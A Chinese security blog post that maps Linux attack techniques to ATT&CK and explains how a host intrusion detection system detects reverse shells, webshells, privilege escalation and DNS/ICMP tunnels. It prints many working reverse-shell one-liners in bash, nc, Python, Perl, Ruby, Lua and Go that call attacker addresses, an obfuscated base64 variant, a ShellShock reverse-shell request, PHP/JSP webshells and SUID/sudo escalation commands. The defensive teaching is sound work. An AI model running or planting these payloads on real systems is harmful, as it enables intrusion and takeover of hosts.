---
layout:     post
title:      Linux 安全对抗与 HIDS 检测
subtitle:   攻击手法原理、实战案例与主机入侵检测系统检测整理
date:       2024-10-06
author:     pandaychen
header-img:
catalog: true
tags:
    - Linux
    - Security
    - HIDS
---

##  0x00    前言

本文系统梳理 Linux 主机安全领域的常见攻击手法、攻击原理及对应的检测策略。文章分为两部分

-   前半部分按 Kill-Chain 阶段逐一剖析各类攻击技术（反弹 Shell、WebShell、提权、Rootkit、无文件攻击、容器逃逸等）
-   后半部分以 HIDS/EDR 视角阐述如何通过 eBPF/内核 hook 检测这些攻击行为

相关参考：

-   [Linux 应急响应手册](https://books.noptrace.com/linux/0.%E5%B0%81%E9%9D%A2/)
-   [MITRE ATT&CK for Linux](https://attack.mitre.org/matrices/enterprise/linux/)

####    MITRE ATT&CK 映射

本文涉及的攻击技术与 ATT&CK 框架的映射关系如下：

| ATT&CK 阶段 | Technique ID | 技术名称 | 本文章节 |
| --- | --- | --- | --- |
| Execution | T1059.004 | Unix Shell | 0x01, 0x02 |
| Execution | T1059.006 | Python | 0x01 |
| Persistence | T1505.003 | Web Shell | 0x03 |
| Privilege Escalation | T1548.001 | Setuid and Setgid | 0x04 |
| Privilege Escalation | T1068 | Exploitation for Privilege Escalation | 0x04 |
| Command and Control | T1572 | Protocol Tunneling | 0x05 |
| Command and Control | T1071 | Application Layer Protocol | 0x05 |
| Defense Evasion | T1014 | Rootkit | 0x06, 0x07 |
| Defense Evasion | T1620 | Reflective Code Loading | 0x08 |
| Execution | T1055 | Process Injection | 0x08 |
| Defense Evasion | T1574.006 | Dynamic Linker Hijacking | 0x09 |
| Impact | T1496 | Resource Hijacking | 0x09 |
| Privilege Escalation | T1611 | Escape to Host | 0x0B |
| Persistence | T1053 | Scheduled Task/Job | 0x0C |
| Persistence | T1098.004 | SSH Authorized Keys | 0x0C |
| Defense Evasion | T1070 | Indicator Removal | 0x0D |

####    入侵过程小结

![ids-attack-flow](https://raw.githubusercontent.com/pandaychen/pandaychen.github.io/refs/heads/master/blog_img/hids/ids-attack-flow.png)

```mermaid
graph LR
    A["1.外部侦查"] --> B["2.外部攻击"]
    B --> C["3.内部侦查"]
    C --> D["4.权限提升"]
    D --> E["5.持久化"]
    E --> F["6.C2通讯"]
    F --> G["7.逃逸/绕过"]
    G --> H["8.攻击目的"]
```

1、外部侦查

-   外部侦查即未获得目标任何权限的情况下，通过网络对目标进行信息/情报收集
-   常见手法为主机扫描，以及应用层扫描

2、外部攻击

-   外部攻击即在收集到对应信息后，通过特定应用，特定漏洞或者主机漏洞来对目标进行攻击，并获取上传/执行等能力的过程
-   外部这里并不仅仅是从外网进入内网，攻击者在内网对健康主机的横向移动对于目标主机也是属于外部的漏洞利用
-   常见手法为RCE，暴力破解，网络劫持等方式

3、内部侦查

-   内部侦查即在攻击者获取对机器本身的攻击能力后，针对受害主机进行信息收集的过程
-   常见手法为利用linux命令对主机信息/进程信息/账号信息/操作记录等敏感信息进行收集，以及对特定业务数据/文件进行收集的过程

4、权限提升

-   权限提升即攻击者在外部攻击或者内部侦查后，在受害主机上获取更高权限（root权限）的行为
-   常见手法为针对进程/应用的权限漏洞进行利用、针对系统权限进行利用、针对运维漏洞（如高权限cronjob）进行利用、容器逃逸等方式

5、持久化

-   持久化即攻击者在主机上通过驻留后门等手法获取更长期留存的行为
-   常见手法为上传后门程序，对进程进行动态注入，在系统上增加rootkit，增加定时/开机任务项等

6、C2通讯

-   C2通讯即受害主机和攻击者的主机进行信息/命令的传输行为，含有一定隐蔽性
-   常见手法为DNS/ICMP/Socks隧道，应用层协议通道（ssh），文件传输协议通道（ftp）等

7、逃逸/绕过/自保护

-   逃逸行为即攻击者试图绕过安全防护以及调查取证的行为，可能发生在Kill-Chain的任何位置
-   常见手法为：清除行为历史，更换文件特征，降低攻击频率，传输/文件加密等行为

8、攻击目的

-   攻击目的涵盖破坏，名誉，利益三个方面，攻击者不同的目的会引发不同的行为
-   常见手法为：DDOS，数据/系统破坏，挖矿，内部信息收集，GetShell，网页篡改等手法

##  0x01    反弹 Shell

反弹shell，通常是攻击机监听在某个TCP/UDP端口（AS 服务端），目标机（受害机 AS 客户端）主动发起请求到攻击机监听的端口，并将其命令行的输入输出转到攻击机，本质是把 `bash` OR `sh` 进程的输入输出重定向到 socket，在 socket 中获取 `stdin[0]`，`stdout[1]` 和 `stderr[2]` 输出到 socket（因为进程通信有较高的复杂性，所以 bash 的输入输出可能是一个 pipe）

反弹Shell的本质可以理解为：**网络通信+命令执行+重定向方式**，变种也很多：

- 网络通信可以使用TCP、UDP、ICMP等协议，TCP协议再细分又可以包含HTTP、HTTPS协议等，UDP包含DNS等
- 命令执行可以通过调用Shell解释器、Glibc、Syscall等方式实现
- 重定向可以通过pipe、成对的伪终端、内存文件等实现

```mermaid
graph LR
    subgraph attacker ["攻击机"]
        NC["nc -lvvp 9999"]
    end
    subgraph victim ["受害机"]
        BASH["bash / sh"]
        FD0["fd 0 stdin"]
        FD1["fd 1 stdout"]
        FD2["fd 2 stderr"]
    end
    BASH --- FD0
    BASH --- FD1
    BASH --- FD2
    FD0 -->|"重定向到 socket"| NC
    FD1 -->|"重定向到 socket"| NC
    FD2 -->|"重定向到 socket"| NC
```

反弹shell的方式较多（根据目标受害主机的安装环境确定），常用如下几种：

-   netcat
-   python / perl / ruby / php / golang
-   bash/sh
-   socat / telnet

####    利用 /bin/bash 反弹 shell（case1：直接 fd 重定向）

1、先启动 server（攻击机开启本地监听，假设攻击机外网为`1.2.3.4`）

```bash
nc -lvvp 9999
```

2、再启动 client（目标受害机主动连接攻击机）

最标准的写法：

```bash
bash -i >& /dev/tcp/1.2.3.4/9999 0>&1
```

其中 `>&` 是 bash 特有的语法，表示将 stdout 和 stderr 同时重定向，`0>&1` 表示将 stdin 重定向到 stdout 所指向的 fd（即 socket）。也可以写作：

```bash
/bin/bash > /dev/tcp/1.2.3.4/9999 0>&1 2>&1 &
```

反弹成功后，`/bin/bash` 的文件描述符（`0/1/2`）会被重定向。server（攻击机） 侧可以控制 client（受害机） 侧的 `/bin/bash` 进程的 `0/1/2`

3、在攻击机上操作

```bash
root@VM-16-15-ubuntu:~# nc -lvvp 9999
Listening on 0.0.0.0 9999
Connection received on localhost 39870
ifconfig        #输入指令即可
docker0: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        inet 172.17.0.1  netmask 255.255.0.0  broadcast 172.17.255.255
        ether 02:42:ed:50:85:fc  txqueuelen 0  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

这种方法的攻击原理是**直接重定向Shell的输入输出到Socket**，检测可以通过检测Shell的标准输入、标准输出是否被重定向到Socket或检测一些简单的主机网络日志特征来实现

![bash-1](https://raw.githubusercontent.com/pandaychen/pandaychen.github.io/refs/heads/master/blog_img/hids/bash-hacker-bianzhong-0.png)

####    利用 pipe 反弹 shell（case2：管道中转）

第二类反弹Shell通过管道（pipe）、伪终端等中转，再重定向Shell的输入输出到中转，达到攻击目的

```bash
# input server 用于发送指令（攻击端）
nc -lvvp 7777
# output server 用于接收执行结果
nc -lvvp 8888

# client（受害机执行）
nc 1.2.3.4 7777 | /bin/bash | nc 1.2.3.4 8888 &
```

这样在攻击端`7777`就可以执行操作指令，在`8888`可以看到指令操作的结果

再列举一下其他的例子：

1、利用有名管道（`mkfifo`）配合SSL加密客户端实现

```bash
#将sh -i的标准输入、标准输出、标准错误重定向到命名管道/tmp/f，同时加密通信数据也流向该命名管道
mkfifo /tmp/f; /bin/sh -i < /tmp/f 2>&1 | openssl s_client -quiet -connect 0.0.XX.XX:666 > /tmp/f
```

![bash-2](https://raw.githubusercontent.com/pandaychen/pandaychen.github.io/refs/heads/master/blog_img/hids/bash-hacker-bianzhong-1.png)

2、其他案例（应用较广）

```bash
# nc 带 -e 参数直接绑定 shell
nc -e /bin/bash 10.10.XX.XX 6060
nc -c bash 10.10.XX.XX 6060

# socat 全双工交互式反弹
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.XX.XX:6060

# mkfifo + nc
mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.XX.XX 6060>/tmp/f

# mkfifo + openssl（加密通信）
mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect 10.10.XX.XX:6060 > /tmp/s; rm /tmp/s

# mknod 创建命名管道
mknod backpipe p; nc 10.10.XX.XX 6060 0<backpipe | /bin/bash 1>backpipe 2>backpipe

# bash 内建 /dev/tcp + exec fd
bash -c 'exec 5<>/dev/tcp/10.10.XX.XX/6060;cat <&5|while read line;do $line >&5 2>&1;done'

# telnet 双向管道
telnet 10.10.10.10 6060 | /bin/bash | telnet 10.10.XX.XX 5050
```

如上图所示，在这些变形的场景下，可能经过层层中转，但无论经过几层最终都会形成一条流动的数据通道。通过跟踪fd和进程的关系可以检测该数据通道

3、利用伪终端中转的方式

```python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.XX.XX",10006));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/bash")'
```

通过伪终端中转与通过管道等中转原理一样，但通过伪终端中转的检测难度大大提升，单从Shell的标准输入输出来看，和正常打开的终端没有什么区别

####    case3：利用高级语言实现

第三种类型反弹Shell通过编程语言实现标准输入的中转，然后重定向命令执行的输入到中转，标准输出和标准错误中转形式不限制

```python
# Python subprocess 方式
python -c "exec(\"import socket, subprocess;s = socket.socket();s.connect(('10.10.XX.XX',6060))\nwhile 1:  proc = subprocess.Popen(s.recv(1024), shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE);s.send(proc.stdout.read()+proc.stderr.read())\")"
```

```lua
-- Lua 反弹 shell
lua5.1 -e 'local host, port = "10.10.XX.XX", 6060 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, "r") local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

```perl
# Perl 反弹 shell
perl -e 'use Socket;$i="10.10.XX.XX";$p=6060;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

```ruby
# Ruby 反弹 shell
ruby -rsocket -e'f=TCPSocket.open("10.10.XX.XX",6060).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

```go
// Golang 反弹 shell（编译后执行）
package main

import (
    "net"
    "os/exec"
)

func main() {
    c, _ := net.Dial("tcp", "10.10.XX.XX:6060")
    cmd := exec.Command("/bin/sh")
    cmd.Stdin = c
    cmd.Stdout = c
    cmd.Stderr = c
    cmd.Run()
}
```

在这种场景下，反弹Shell的命令执行和正常业务行为变得更加难以区分

####    反弹shell的检测思路（受害机）

1、先检查进程的socket情况

对于case1，检查 `/proc/<pid>/fd`，查看反弹进程打开的 fd 是否建立 socket 连接

```bash
root@VM-16-15-ubuntu:~# ls -al /proc/3923150/fd
total 0
dr-x------ 2 root root  0 Nov  1 16:57 .
dr-xr-xr-x 9 root root  0 Nov  1 16:56 ..
lrwx------ 1 root root 64 Nov  1 16:57 0 -> 'socket:[219665628]'
lrwx------ 1 root root 64 Nov  1 16:57 1 -> 'socket:[219665628]'
lrwx------ 1 root root 64 Nov  1 16:57 2 -> 'socket:[219665628]'
```

对于case2，bash 进程的输入输出都来自其他进程的 pipe（ `0/1` 都绑定到 pipe 非 socket），此情况需要追溯到上一级进程的输入输出继续排查（不管做了多少层的 pipe，反弹 shell 的本质是将 server 的输入传递给 client 的 `bash`，肯定存在 socket 连接）

```bash
root@VM-16-15-ubuntu:~/# ls -al /proc/1026073/fd
total 0
dr-x------ 2 root root  0 Nov  4 13:39 .
dr-xr-xr-x 9 root root  0 Nov  4 13:02 ..
lr-x------ 1 root root 64 Nov  4 13:39 0 -> 'pipe:[226852419]'
l-wx------ 1 root root 64 Nov  4 13:39 1 -> 'pipe:[226852421]'
lrwx------ 1 root root 64 Nov  4 13:39 2 -> /dev/pts/3
```

跟进程树继续跟踪上一级，发现 pipe 的进程建立了 socket 连接，存在反弹 shell 的风险

```bash
  │   │└─bash,3919934
  │   │  ├─bash,1026073
  │   │  ├─nc,1026072 127.0.0.1 7777
  │   │  └─nc,1026074 127.0.0.1 8888

root@VM-16-15-ubuntu:~/# ps aux|grep nc
root     1026067  0.0  0.0   3536  1216 pts/1    S+   15:19   0:00 nc -lvv 7777
root     1026070  0.0  0.0   3536  1184 pts/5    S+   15:19   0:00 nc -lvv 8888
root     1026072  0.0  0.0   3536  2144 pts/3    S    15:19   0:00 nc 127.0.0.1 7777
root     1026074  0.0  0.0   3536  2068 pts/3    S    15:19   0:00 nc 127.0.0.1 8888
root     1026129  0.0  0.0   6480  2236 pts/7    S+   15:19   0:00 grep --color=auto nc
root@VM-16-15-ubuntu:~/# ls -al /proc/1026072/fd
total 0
dr-x------ 2 root root  0 Nov  4 15:19 .
dr-xr-xr-x 9 root root  0 Nov  4 15:19 ..
lrwx------ 1 root root 64 Nov  4 15:19 0 -> /dev/pts/3
l-wx------ 1 root root 64 Nov  4 15:19 1 -> 'pipe:[227094095]'
lrwx------ 1 root root 64 Nov  4 15:19 2 -> /dev/pts/3
lrwx------ 1 root root 64 Nov  4 15:19 3 -> 'socket:[227093293]'
root@VM-16-15-ubuntu:~/# ls -al /proc/1026074/fd
total 0
dr-x------ 2 root root  0 Nov  4 15:19 .
dr-xr-xr-x 9 root root  0 Nov  4 15:19 ..
lr-x------ 1 root root 64 Nov  4 15:19 0 -> 'pipe:[227094097]'
lrwx------ 1 root root 64 Nov  4 15:19 1 -> /dev/pts/3
lrwx------ 1 root root 64 Nov  4 15:19 2 -> /dev/pts/3
lrwx------ 1 root root 64 Nov  4 15:19 3 -> 'socket:[227094117]'
```

2、检查进程链（进程的树状结构）

异常的进程链特征：Web 服务进程（如 `java`、`php-fpm`）的子进程出现 `bash`/`sh`，且子进程存在外连 socket

3、检测反连进程对外的CONNECT连接

```json
{"time":1730373034,"cgroupid":75819,"ns":4026531836,"pid":3520734,"tid":3520734,"uid":0,"gid":0,"ppid":3518138,"pgid":3520734,"comm":"bash","pcomm":"bash","nodename":"VM-16-15-ubuntu","retval":0,"username":"root","exe":"/usr/bin/bash","syscall":"connect","ppid_argv":"-bash","pgid_argv":"-bash","pod_name":"-1","family":2,"dport":9999,"dip":"1.2.3.4","sport":56022,"sip":"127.0.0.1"}
```

4、基于 `execve` + `connect` 事件关联

通过 HIDS 的 eBPF hook 同时捕获 `execve` 和 `connect` 事件，当发现一个 shell 进程（`bash`/`sh`/`dash`/`zsh`）在短时间窗口内发起了 `connect` 外连，且目标不是本地地址，高概率为反弹 shell

5、基于 `dup2` / `dup3` 系统调用检测

当 `dup2(socket_fd, 0/1/2)` 被调用时，说明正在将 socket fd 复制到 stdin/stdout/stderr，这是反弹 shell 的核心操作（Tracee 的 TRC-101 `stdio_over_socket` 就是基于此原理）

其他一些检测思路及方法，可以参考[云安全中心反弹Shell多维检测技术详解](https://help.aliyun.com/zh/security-center/user-guide/detect-reverse-shells-from-multiple-dimensions?spm=a2c4g.11186623.help-menu-28498.d_2_5_0_3_1.95b54ad2uRk0e2&scm=20140722.H_206139._.OR_help-T_cn-DAS-zh-V_1)

##  0x02    Bash 相关

####    bash 反弹原理与变体

bash 是 Linux 系统最常见的 shell 解释器，其内建的 `/dev/tcp` 和 `/dev/udp` 伪设备文件是反弹 shell 的重要基础

**`/dev/tcp` 伪设备原理**

`/dev/tcp/host/port` 不是真正的设备文件，而是 bash 内建的特殊路径。当 bash 打开这个路径时，它会自动创建一个 TCP socket 并 connect 到指定的 `host:port`，返回一个可读写的文件描述符。同理 `/dev/udp/host/port` 创建 UDP socket

```bash
# 验证 /dev/tcp 可用性
echo "test" > /dev/tcp/127.0.0.1/22
# 如果 22 端口开放，则命令返回 0
```

**`bash -i` 交互模式**

`-i` 参数使 bash 以交互模式运行，会输出提示符（`$` / `#`）并读取用户输入，反弹 shell 常用此参数以获取完整的交互式体验

**`exec` 与文件描述符复用**

```bash
# 创建 fd 5 双向绑定到 socket
exec 5<>/dev/tcp/1.2.3.4/9999

# 将 fd 5 的输入传给 bash 执行，输出回写到 fd 5
cat <&5 | while read line; do $line 2>&1 | tee >&5; done

# 也可以直接绑定 stdin/stdout/stderr
exec 0<&5 1>&5 2>&5
/bin/bash -i
```

**bash 反弹 shell 变体汇总**

```bash
# 变体 1：标准交互式反弹（最常见）
bash -i >& /dev/tcp/1.2.3.4/9999 0>&1

# 变体 2：exec 双向绑定
bash -c 'exec 5<>/dev/tcp/1.2.3.4/9999;exec 0<&5 1>&5 2>&5;/bin/bash -i'

# 变体 3：exec + cat 循环
bash -c 'exec 5<>/dev/tcp/1.2.3.4/9999;cat <&5|while read line;do $line >&5 2>&1;done'

# 变体 4：0<&196 技巧（规避简单特征检测）
0<&196;exec 196<>/dev/tcp/1.2.3.4/9999;sh <&196 >&196 2>&196

# 变体 5：UDP 反弹
bash -i >& /dev/udp/1.2.3.4/9999 0>&1

# 变体 6：base64 编码绕过 WAF/IDS
echo "YmFzaCAtaSA+JiAvZGV2L3RjcC8xLjIuMy40Lzk5OTkgMD4mMQ==" | base64 -d | bash
```

TODO

####    bash 提权

**SUID bash 提权**

当 `/bin/bash` 被设置了 SUID 位时，可以通过 `-p` 参数保留 effective UID 不降权：

```bash
# 查找 SUID 的 bash
find / -perm -4000 -name "bash" 2>/dev/null

# 利用 SUID bash 提权（-p 表示不重置 effective uid）
/bin/bash -p
# 此时 euid=0，拥有 root 权限
```

原理：默认情况下 bash 启动时会将 effective UID 重置为 real UID（安全措施），但 `-p` 参数会禁用这个行为

**bash 环境变量注入提权**

```bash
# BASH_ENV 注入：当 bash 以非交互模式启动时会执行 BASH_ENV 指定的文件
export BASH_ENV=/tmp/evil.sh
# 如果某个 SUID 程序内部调用了 bash 脚本，则会先执行 evil.sh

# ENV 注入：sh 的等效变量
export ENV=/tmp/evil.sh
```

**bash 函数导出覆盖**

```bash
# 导出一个函数覆盖系统命令
function /usr/bin/id { /bin/bash -p; }
export -f /usr/bin/id
# 当 SUID 程序调用 id 命令时会执行提权的 bash
```

**ShellShock 漏洞（CVE-2014-6271）**

ShellShock 是 bash 的一个严重漏洞，影响 bash 4.3 及之前版本。漏洞原理是 bash 在处理环境变量中的函数定义时，会继续执行函数定义后面的命令

```bash
# 漏洞验证
env x='() { :;}; echo vulnerable' bash -c "echo test"
# 如果输出 vulnerable，则存在漏洞

# 利用场景：CGI 环境下通过 HTTP Header 注入
curl -H "User-Agent: () { :;}; /bin/bash -i >& /dev/tcp/1.2.3.4/9999 0>&1" http://target/cgi-bin/test.cgi
```

漏洞利用条件：目标运行存在漏洞版本的 bash，且攻击者能控制传入 bash 的环境变量（如 CGI 程序通过环境变量接收 HTTP Header）

##  0x03    WebShell

WebShell 是一种可执行 Shell 命令的脚本文件（常见的有 PHP、JSP、ASP 等），可以通过 Web 应用程序执行，从而控制服务器。黑客利用 Web 应用程序漏洞将 WebShell 文件上传到受害主机上，并通过 WebShell 文件实现对受害主机的控制

1.  攻击者利用 WebApp漏洞将 PHP WebShell 文件上传到目标服务器
2.  攻击者通过浏览器访问 PHP WebShell 文件，建立与 WebShell 文件的连接
3.  WebShell 文件进行身份认证，认证通过后，攻击者就可以执行 Shell 命令，进而控制目标服务器

通俗点说，如果通过webshell能找到一种方法让受害者服务器执行`/bin/bash > /dev/tcp/1.2.3.4/9999 0>&1 2>&1 &`，就可以使用反弹shell攻击拿到受害主机的shell了

```mermaid
graph TD
    A["攻击者"] -->|"1.上传WebShell"| B["Web应用漏洞"]
    B -->|"文件上传/写入"| C["WebShell文件落盘"]
    A -->|"2.访问WebShell"| C
    C -->|"3.执行命令"| D["Shell解释器"]
    D -->|"4.返回结果"| A
    C -->|"或：反弹Shell"| E["反弹到C2服务器"]
```

####    WebShell 分类

| 类型 | 特点 | 典型示例 |
| --- | --- | --- |
| 一句话木马 | 体积极小（通常一行代码），功能简单 | `<?php eval($_POST['cmd']);?>` |
| 小马 | 体积小，功能有限，通常用于上传大马 | 文件上传功能的 shell |
| 大马 | 功能完整，包含文件管理/数据库操作/命令执行等 | b374k, c99 |
| 内存马 | 不落盘，驻留在应用内存中 | Java Agent 内存马、Filter/Servlet 内存马 |
| 加密马 | 通信加密，规避流量检测 | 冰蝎等 |

####    PHP WebShell 典型代码

```php
<?php
// 最简单的一句话木马
eval($_POST['cmd']);
?>

<?php
// 利用 system() 执行命令
system($_GET['cmd']);
?>

<?php
// 变形混淆：字符串拼接绕过静态检测
$a = "sys"."tem";
$a($_GET['cmd']);
?>

<?php
// 变形混淆：base64 编码
eval(base64_decode("c3lzdGVtKCRfR0VUWydjbWQnXSk7"));
?>

<?php
// 利用 assert() 执行（PHP < 7.2）
assert($_POST['cmd']);
?>

<?php
// 利用 preg_replace 的 /e 修饰符（PHP < 7.0）
preg_replace('/.*/e', $_POST['cmd'], '');
?>

<?php
// 利用回调函数
call_user_func('assert', $_POST['cmd']);
array_map('assert', array($_POST['cmd']));
?>
```

####    JSP WebShell 示例

```jsp
<%
// JSP 一句话木马
Runtime rt = Runtime.getRuntime();
String[] commands = {"/bin/sh", "-c", request.getParameter("cmd")};
Process proc = rt.exec(commands);
java.io.InputStream is = proc.getInputStream();
java.io.BufferedReader reader = new java.io.BufferedReader(new java.io.InputStreamReader(is));
String line;
while ((line = reader.readLine()) != null) {
    out.println(line);
}
%>
```

####    WebShell 管理工具通信特征

| 工具 | 通信特征 | 加密方式 |
| --- | --- | --- |
| 中国菜刀 | POST 请求，明文传输 `eval` 代码 | 无加密（base64 编码） |
| 蚁剑 (AntSword) | POST 请求，支持自定义编码器 | 可选 RSA/AES 加密 |
| 冰蝎 (Behinder) | 双向 AES 加密，动态密钥协商 | AES-128-CBC |
| 哥斯拉 (Godzilla) | 自定义加密协议，支持多种 payload | AES/XOR 等多种 |

####    WebShell 检测思路

1. **文件特征检测**：扫描 Web 目录下的脚本文件，匹配已知 WebShell 特征（`eval`、`system`、`exec`、`passthru` 等危险函数）
2. **流量特征检测**：监控 HTTP 请求中的异常参数（如 POST body 中包含 base64 编码的命令、异常的 User-Agent）
3. **行为检测**：Web 服务进程（`httpd`/`nginx`/`php-fpm`/`java`）产生了 shell 子进程（`bash`/`sh`），这在正常业务中极为罕见
4. **文件变更监控**：通过 inotify 或 eBPF 监控 Web 目录的文件创建/修改事件
5. **统计分析**：对访问量极低但产生了命令执行行为的 URL 进行标记

##  0x04    提权漏洞

提权（Privilege Escalation）是攻击者从低权限用户（如 `www-data`、普通用户）获取 root 权限的过程

```mermaid
graph TD
    A["低权限用户"] --> B{"提权路径"}
    B -->|"SUID/SGID"| C["利用 SUID 二进制文件"]
    B -->|"sudo 配置不当"| D["利用 sudo 规则"]
    B -->|"内核漏洞"| E["DirtyPipe/DirtyCow 等"]
    B -->|"Capability"| F["危险 Capability 利用"]
    B -->|"Polkit/pkexec"| G["CVE-2021-4034"]
    C --> H["root 权限"]
    D --> H
    E --> H
    F --> H
    G --> H
```

####    SUID/SGID 提权

SUID（Set User ID）位使得程序以文件所有者（通常是 root）的权限运行，而非执行者的权限

```bash
# 查找系统中所有 SUID 文件
find / -perm -4000 -type f 2>/dev/null

# 查找 SGID 文件
find / -perm -2000 -type f 2>/dev/null
```

利用 [GTFOBins](https://gtfobins.github.io/) 上常见的 SUID 提权方式：

```bash
# find 提权
find . -exec /bin/sh -p \;

# vim 提权
vim -c ':!/bin/sh'

# python 提权
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'

# nmap 提权（旧版本有 --interactive 模式）
nmap --interactive
!sh

# cp/mv 提权：覆盖 /etc/passwd 或 /etc/shadow
# 生成密码 hash
openssl passwd -1 -salt hacker password123
# 构造恶意行: hacker:$1$hacker$xxxxx:0:0::/root:/bin/bash
# 用 SUID 的 cp 覆盖 /etc/passwd

# less/more 提权
less /etc/passwd
!/bin/sh

# awk 提权
awk 'BEGIN {system("/bin/sh")}'
```

####    sudo 配置不当提权

```bash
# 信息收集：查看当前用户的 sudo 权限
sudo -l

# NOPASSWD 滥用示例
# 如果输出: (ALL) NOPASSWD: /usr/bin/vim
sudo vim -c ':!/bin/bash'

# 如果输出: (ALL) NOPASSWD: /usr/bin/find
sudo find /tmp -exec /bin/bash \;

# 如果输出: (ALL) NOPASSWD: /usr/bin/python3
sudo python3 -c 'import os; os.system("/bin/bash")'

# 如果输出: (ALL) NOPASSWD: /usr/bin/env
sudo env /bin/bash

# 如果输出: (ALL) NOPASSWD: /usr/bin/awk
sudo awk 'BEGIN {system("/bin/bash")}'
```

**CVE-2021-3156（Baron Samedit）**

影响 sudo 1.8.2-1.8.31p2 和 1.9.0-1.9.5p1。漏洞存在于 `sudoedit`（即 `sudo -e`）中的堆缓冲区溢出，允许任意本地用户获得 root 权限

```bash
# 检测是否存在漏洞
sudoedit -s '\' $(python3 -c 'print("A"*65536)')
# 如果 segfault 则存在漏洞
```

####    Linux 内核提权

**DirtyPipe（CVE-2022-0847）**

影响 Linux 5.8 及以上内核。攻击者可以通过 `splice()` 系统调用向任意可读文件的 page cache 中写入数据，从而覆盖只读文件（如 `/etc/passwd`）

```c
// DirtyPipe 利用原理（简化）
// 1. 创建 pipe
// 2. 填满 pipe 然后清空（使 pipe_buffer 的 PIPE_BUF_FLAG_CAN_MERGE 标志位被设置）
// 3. splice() 将目标文件内容关联到 pipe
// 4. 向 pipe 写入数据 -> 由于 CAN_MERGE 标志，数据直接写入 page cache
// 5. 目标文件内容被篡改
```

**DirtyCow（CVE-2016-5195）**

影响几乎所有 Linux 内核版本。利用内核 COW（Copy-on-Write）机制的竞态条件，可以写入只读内存映射，典型利用方式是修改 `/etc/passwd` 添加 root 用户

####    Capability 提权

Linux Capability 将 root 的特权分解为多个独立的能力，某些危险的 Capability 可被利用提权

```bash
# 查找具有特殊 Capability 的文件
getcap -r / 2>/dev/null

# cap_setuid 提权
# 如果 python3 有 cap_setuid+ep
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# cap_dac_override 提权（绕过文件权限检查）
# 可以直接读写任意文件

# cap_sys_admin 提权
# 可以 mount 文件系统，等同于 root
```

####    Polkit pkexec 提权（CVE-2021-4034）

Polkit 的 `pkexec` 工具存在本地提权漏洞，影响几乎所有主流 Linux 发行版。漏洞原理是 `pkexec` 在处理命令行参数时，当 `argc == 0` 时会发生越界读写，攻击者可以通过精心构造的环境变量注入恶意共享库

```bash
# 检查是否存在漏洞
ls -la /usr/bin/pkexec
# 如果有 SUID 位且版本 < 0.120，则可能存在漏洞
```

####    提权检测思路

- **监控 `commit_creds` 调用**：当 UID 从非 `0` 变为 `0` 时产生告警（----- `kprobe/commit_creds`、Elkeid `update_cred` DataType 604）
- **SUID 文件审计**：定期扫描 SUID/SGID 文件列表并与基线对比
- **sudoers 文件监控**：监控 `/etc/sudoers` 和 `/etc/sudoers.d/` 的修改事件（Tracee TRC-1028）
- **内核漏洞利用检测**：监控异常的 `splice`/`mmap`/`madvise` 系统调用序列

##  0x05    网络隧道与 C2 通信

####    异常外连检测

基于ebpf机制的检测，思路是通过 `kprobe/kretprobe/tracepoint` 等跟踪所有 IPv4/IPv6 连接尝试，针对非保留地址的dest IP 匹配是否命中恶意IP库

典型的hook点有：
- `tracepoint/syscalls/sys_enter_connect`
- `tracepoint/syscalls/sys_exit_connect`
- `kprobe/security_socket_connect`（LSM hook，可获取更完整的上下文）

检测维度：
1. 进程+目标 IP 关联：非预期进程（如 `bash`、`python`）向外网 IP 发起连接
2. 目标 IP/域名匹配威胁情报库
3. 连接时间异常（凌晨时段的外连）
4. 连接频率异常（短时间大量外连尝试）

####    DNS 隧道

DNS 隧道利用 DNS 协议传输非 DNS 数据（命令、文件等），由于 DNS 流量通常不受防火墙限制，是隐蔽性较高的 C2 通道

**原理**

```mermaid
graph LR
    A["受害机"] -->|"DNS 查询: data.evil.com"| B["DNS 服务器"]
    B -->|"递归查询"| C["攻击者控制的 DNS 服务器"]
    C -->|"DNS 响应（含命令）"| B
    B -->|"转发响应"| A
```

攻击者将数据编码后嵌入 DNS 查询的子域名中（如 `base64data.c2.evil.com`），攻击者控制的权威 DNS 服务器解码子域名获取数据，并将命令编码在 DNS 响应（TXT/CNAME/A 记录）中返回

**常用工具**

- [iodine](https://code.kryo.se/iodine/)：将 IPv4 流量封装在 DNS 查询中，支持 NULL/TXT/CNAME 等多种记录类型
- [dnscat2](https://github.com/iagox86/dnscat2)：加密的 DNS 隧道工具，支持交互式 shell
- [dns2tcp](https://github.com/alex-sector/dns2tcp)：将 TCP 连接封装在 DNS 流量中

todo：常见的dns恶意域名

**检测方法**

| 检测维度 | 判定标准 |
| --- | --- |
| 查询长度 | 子域名长度异常偏长（正常域名标签一般不超过 20 字符） |
| 查询频率 | 短时间内对同一域名大量查询 |
| 熵值分析 | 子域名的信息熵异常偏高（编码数据的熵接近随机值） |
| 记录类型 | 大量 TXT/NULL 记录查询（正常业务以 A/AAAA 为主） |
| 响应大小 | TXT 响应载荷异常偏大 |

####    ICMP 隧道

利用 ICMP Echo Request/Reply 的 data 字段传输数据，由于 ICMP 通常不被防火墙过滤且不需要端口

**常用工具**

- [icmpsh](https://github.com/bdamele/icmpsh)：简单的 ICMP 反弹 shell
